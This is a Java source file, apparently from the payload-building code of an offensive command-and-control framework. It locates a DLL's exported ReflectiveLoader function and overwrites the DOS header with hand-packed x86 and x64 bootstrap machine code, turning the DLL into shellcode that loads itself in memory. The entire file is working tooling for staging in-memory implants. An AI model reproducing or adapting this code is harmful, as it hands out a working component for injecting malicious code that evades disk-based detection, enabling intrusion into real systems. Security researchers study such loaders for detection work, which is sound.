package common;

import pe.PEParser;

import java.util.Iterator;
import java.util.List;

public class ReflectiveDLL {
    public static final int EXIT_FUNK_PROCESS = 1453503984;
    public static final int EXIT_FUNK_THREAD = 170532320;

    public static void setReflectiveLoader(PEParser peParser, byte[] dll, byte[] reflectiveLoader, ReflectiveLoaderInfo reflectiveLoaderInfo) {
        String log = "Function Offset: " + reflectiveLoaderInfo.offset + " Real Offset: " + reflectiveLoaderInfo.realOffset + " Loader Length: " + reflectiveLoader.length + " Reserved Space: " + reflectiveLoaderInfo.length + " Total Space: " + reflectiveLoaderInfo.totalLength;
        DevLog.log(DevLog.STORY.CS0541, ReflectiveDLL.class, "setReflectiveLoader", log);
        System.arraycopy(reflectiveLoader, 0, dll, reflectiveLoaderInfo.offset, reflectiveLoader.length);
    }

    public static int findReflectiveLoader(PEParser peParser) {
        List var1 = peParser.getExportedFunctions();
        Iterator var2 = var1.iterator();

        String var3;
        do {
            if (!var2.hasNext()) {
                return -1;
            }

            var3 = (String) var2.next();
        } while (!var3.contains("ReflectiveLoader"));

        return peParser.getFunctionOffset(var3);
    }

    public static int findReflectiveLoader(byte[] dll) {
        try {
            return findReflectiveLoader(PEParser.load(dll));
        } catch (Exception exception) {
            MudgeSanity.logException("Could not find Reflective Loader", exception, false);
            return -1;
        }
    }

    public static ReflectiveLoaderInfo getReflectiveLoaderInfo(PEParser peParser, byte[] dll) {
        ReflectiveLoaderInfo reflectiveLoaderInfo = new ReflectiveLoaderInfo();
        reflectiveLoaderInfo.offset = findReflectiveLoader(peParser);

        if (reflectiveLoaderInfo.offset < 1) {
            throw new IllegalStateException("Reflective Loader Offset was not found.");
        } else {
            byte[] placeholder = new byte[]{-52, -112, -112, -112, -112, -112, -112, -112};
            reflectiveLoaderInfo.realOffset = CommonUtils.indexOf(dll, placeholder, reflectiveLoaderInfo.offset, reflectiveLoaderInfo.offset + 64);

            String step = "Reflective Loader Space Offset: " + reflectiveLoaderInfo.offset + " Real Offset: " + reflectiveLoaderInfo.realOffset;
            DevLog.log(DevLog.STORY.CS0541, ReflectiveDLL.class, "getReflectiveLoaderInfo", step);

            if (reflectiveLoaderInfo.realOffset > 0) {
                reflectiveLoaderInfo.length = findReflectiveLoaderLength(dll, reflectiveLoaderInfo.realOffset);
            } else {
                reflectiveLoaderInfo.realOffset = reflectiveLoaderInfo.offset;
                reflectiveLoaderInfo.length = findReflectiveLoaderLength(dll, reflectiveLoaderInfo.realOffset);
            }

            reflectiveLoaderInfo.totalLength = reflectiveLoaderInfo.length + (reflectiveLoaderInfo.realOffset - reflectiveLoaderInfo.offset);
            step = "Adjusted Reflective Loader Space Offset: " + reflectiveLoaderInfo.offset + " Real Offset: " + reflectiveLoaderInfo.realOffset + " Length: " + reflectiveLoaderInfo.length + " Total Length: " + reflectiveLoaderInfo.totalLength;

            DevLog.log(DevLog.STORY.CS0541, ReflectiveDLL.class, "getReflectiveLoaderInfo", step);
            if (reflectiveLoaderInfo.length <= 0) {
                CommonUtils.print_error("Reflective Loader Space length is zero. Something is wrong!");
            }

            return reflectiveLoaderInfo;
        }
    }

    public static int findReflectiveLoaderLength(byte[] dll, int offset) {
        String step = "Finding Reflective Loader Length at Offset: " + offset;
        DevLog.log(DevLog.STORY.CS0541, ReflectiveDLL.class, "findReflectiveLoaderLength", step);

        if (dll == null) {
            throw new NullPointerException("Reflective loader info error. Data is null.");
        } else if (dll.length < offset + 1) {
            throw new IllegalArgumentException("Reflective loader offset (" + offset + ") is beyond data length(" + dll.length + ").");
        } else {
            int length;
            for (length = 0; offset + length < dll.length; ++length) {
                if ((dll[offset + length] & 255) != 204 && (dll[offset + length] & 255) != 144) {
                    step = "Found Reflective Loader Length: " + length;
                    DevLog.log(DevLog.STORY.CS0541, ReflectiveDLL.class, "findReflectiveLoaderLength", step);
                    return length;
                }
            }

            CommonUtils.print_error("Something went wrong. End of reflective loader space was not found.");
            return length;
        }
    }

    public static boolean is64(byte[] pe) {
        try {
            PEParser peParser = PEParser.load(pe);
            return peParser.is64();
        } catch (Exception var2) {
            MudgeSanity.logException("Could not find parse PE header in binary blob", var2, false);
            return false;
        }
    }

    public static byte[] patchDOSHeader(byte[] var0) {
        return patchDOSHeader(var0, EXIT_FUNK_PROCESS);
    }

    public static byte[] patchDOSHeader(byte[] var0, int var1) {
        int reflectiveLoaderOffset = findReflectiveLoader(var0);
        if (is64(var0)) {
            throw new RuntimeException("x64 DLL passed to x86 patch function");
        } else if (reflectiveLoaderOffset < 0) {
            return new byte[0];
        } else {
            Packer packer = new Packer();
            packer.little();
            packer.addByte(77);
            packer.addByte(90);
            packer.addByte(232);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(91);
            packer.addByte(82);
            packer.addByte(69);
            packer.addByte(85);
            packer.addByte(137);
            packer.addByte(229);
            packer.addByte(129);
            packer.addByte(195);
            packer.addInt(reflectiveLoaderOffset - 7);
            packer.addByte(255);
            packer.addByte(211);
            packer.addByte(137);
            packer.addByte(195);
            packer.addByte(87);
            packer.addByte(104);
            packer.addByte(4);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(80);
            packer.addByte(255);
            packer.addByte(208);
            packer.addByte(104);
            packer.addInt(var1);
            packer.addByte(104);
            packer.addByte(5);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(80);
            packer.addByte(255);
            packer.addByte(211);

            byte[] var4 = packer.getBytes();
            if (var4.length > 60) {
                CommonUtils.print_error("bootstrap length is: " + var4.length + " (it's too big!)");
                return new byte[0];
            } else {
                System.arraycopy(var4, 0, var0, 0, var4.length);
                return var0;
            }
        }
    }

    public static byte[] patchDOSHeaderX64(byte[] var0) {
        return patchDOSHeaderX64(var0, EXIT_FUNK_PROCESS);
    }

    public static byte[] patchDOSHeaderX64(byte[] dll, int var1) {
        int reflectiveLoaderOffset = findReflectiveLoader(dll);
        if (!is64(dll)) {
            throw new RuntimeException("x86 DLL passed to x64 patch function");
        } else if (reflectiveLoaderOffset < 0) {
            return new byte[0];
        } else {
            Packer packer = new Packer();
            packer.little();
            packer.addByte(77);
            packer.addByte(90);
            packer.addByte(65);
            packer.addByte(82);
            packer.addByte(85);
            packer.addByte(72);
            packer.addByte(137);
            packer.addByte(229);
            packer.addByte(72);
            packer.addByte(129);
            packer.addByte(236);
            packer.addByte(32);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(72);
            packer.addByte(141);
            packer.addByte(29);
            packer.addByte(234);
            packer.addByte(255);
            packer.addByte(255);
            packer.addByte(255);
            packer.addByte(72);
            packer.addByte(129);
            packer.addByte(195);
            packer.addInt(reflectiveLoaderOffset);
            packer.addByte(255);
            packer.addByte(211);
            packer.addByte(72);
            packer.addByte(137);
            packer.addByte(195);
            packer.addByte(73);
            packer.addByte(137);
            packer.addByte(248);
            packer.addByte(104);
            packer.addByte(4);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(90);
            packer.addByte(255);
            packer.addByte(208);
            packer.addByte(65);
            packer.addByte(184);
            packer.addInt(var1);
            packer.addByte(104);
            packer.addByte(5);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(0);
            packer.addByte(90);
            packer.addByte(255);
            packer.addByte(211);

            byte[] var4 = packer.getBytes();
            if (var4.length > 60) {
                CommonUtils.print_error("bootstrap length is: " + var4.length + " (it's too big!)");
                return new byte[0];
            } else {
                System.arraycopy(var4, 0, dll, 0, var4.length);
                return dll;
            }
        }
    }
}
